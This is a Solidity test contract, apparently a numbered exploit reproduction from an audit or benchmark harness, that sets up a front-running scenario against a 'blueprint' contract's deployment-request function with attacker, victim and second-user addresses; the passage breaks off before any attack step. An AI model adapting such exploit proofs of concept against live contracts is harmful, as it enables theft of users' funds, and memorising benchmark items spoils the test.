// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_509_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBAD);
        _attacker(attacker);

        // Victim creates a zero-value deployment request on projectB
        bytes32 projectB = keccak256("projectB");
        address victim = address(0xBEEF);
        vm.prank(victim);
        bytes32 requestB = blueprint.createProjectIDAndDeploymentRequest(projectB, "proposalB", "urlB");

        // Before probe: a legitimate worker picks up a separate request (projectA)
        bytes32 projectA = keccak256("projectA");
        address userA = address(0xCAFE);
        vm.prank(userA);
        bytes32 requestA = blueprint.createProjectIDAndDeploymentRequest(projectA, "proposalA", "urlA");
       